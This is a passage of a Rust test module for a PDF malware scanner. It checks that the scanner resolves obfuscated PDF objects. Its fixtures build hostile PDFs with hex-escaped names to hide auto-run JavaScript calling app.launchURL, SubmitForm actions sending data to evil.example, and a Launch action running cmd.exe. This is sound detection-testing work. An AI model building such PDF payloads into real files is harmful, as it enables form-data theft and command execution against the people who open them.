        out.extend_from_slice(bytes);
        let mut s1: u32 = 1;
        let mut s2: u32 = 0;
        for &b in bytes {
            s1 = (s1 + u32::from(b)) % 65_521;
            s2 = (s2 + s1) % 65_521;
        }
        out.extend_from_slice(&((s2 << 16) | s1).to_be_bytes());
        out
    }

    #[test]
    fn hex_escaped_keys_and_submit_form_urls_are_extracted() {
        assert_eq!(
            values_after(
                b"<< /U#52I (https://evil.example/u) /J#53 (app.alert(1)) >>",
                "URI",
                10,
                256
            ),
            vec!["https://evil.example/u".to_owned()]
        );
        assert_eq!(
            values_after(b"<< /J#53 (app.alert(1)) >>", "JS", 10, 256),
            vec!["app.alert(1)".to_owned()]
        );

        let pdf = b"%PDF-1.7\n\
1 0 obj << /S /Submit#46orm /#46 (https://evil.example/direct) >> endobj\n\
2 0 obj << /F << /FS /URL /F (https://evil.example/nested) >> /S /SubmitForm >> endobj\n\
3 0 obj << /#53/Submit#46orm/#46 4 0 R >> endobj\n\
4 0 obj << /FS /URL /F (https://evil.example/indirect) >> endobj\n\
5 0 obj << /Type /Action /S /Launch /F (cmd.exe) >> endobj\n%%EOF\n";
        let report = crate::scan_default(pdf);
        let targets: Vec<&str> = report.external_refs.iter().map(|r| r.target.as_str()).collect();
        assert!(targets.contains(&"https://evil.example/direct"), "{targets:?}");
        assert!(targets.contains(&"https://evil.example/nested"), "{targets:?}");
        assert!(targets.contains(&"https://evil.example/indirect"), "{targets:?}");
        assert!(!targets.contains(&"cmd.exe"), "{targets:?}");
    }

    #[test]
    fn indirect_js_stream_is_resolved_for_analysis() {
        let js = b"app.launchURL('https://evil.example/p');";
        let compressed = zlib_stored(js);
        let mut pdf = b"%PDF-1.7\n\
1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n\
2 0 obj << /S /Java#53cript /J#53 3 0 R >> endobj\n"
            .to_vec();
        pdf.extend_from_slice(
            format!("3 0 obj << /Filter /FlateDecode /Length {} >>\nstream\n", compressed.len())
                .as_bytes(),
        );
        pdf.extend_from_slice(&compressed);
        pdf.extend_from_slice(b"\nendstream\nendobj\n%%EOF\n");
        let report = crate::scan_default(&pdf);
        assert!(report.findings.iter().any(|f| f.kind == ThreatKind::PdfJavaScript));
        assert!(
            report.macros.iter().any(|m| m.source.contains("app.launchURL")),
            "expected indirect JS source in report.macros, got {:?}",
            report.macros
        );
    }

    #[test]
    fn unresolved_indirect_js_keeps_default_severity_and_jbig2_wording_is_honest() {
        let pdf = b"%PDF-1.7\n\
1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n\
2 0 obj << /S /JavaScript /JS 99 0 R >> endobj\n\
3 0 obj << /Filter /JBIG2Decode /Length 0 >>\nstream\n\nendstream\nendobj\n%%EOF\n";
        let report = crate::scan_default(pdf);
        let js_finding = report
            .findings
            .iter()
            .find(|f| f.kind == ThreatKind::PdfJavaScript)
            .expect("PdfJavaScript finding");
        assert_eq!(js_finding.severity, ThreatKind::PdfJavaScript.default_severity());
        let jbig2_finding = report
            .findings
            .iter()
            .find(|f| f.kind == ThreatKind::UnsupportedFormat && f.detail.contains("JBIG2"))
            .expect("JBIG2 finding");
        assert!(jbig2_finding.detail.contains("not decoded by Arca's previewer"));
        assert!(!jbig2_finding.detail.contains("sandboxed decoder"));
    }
}
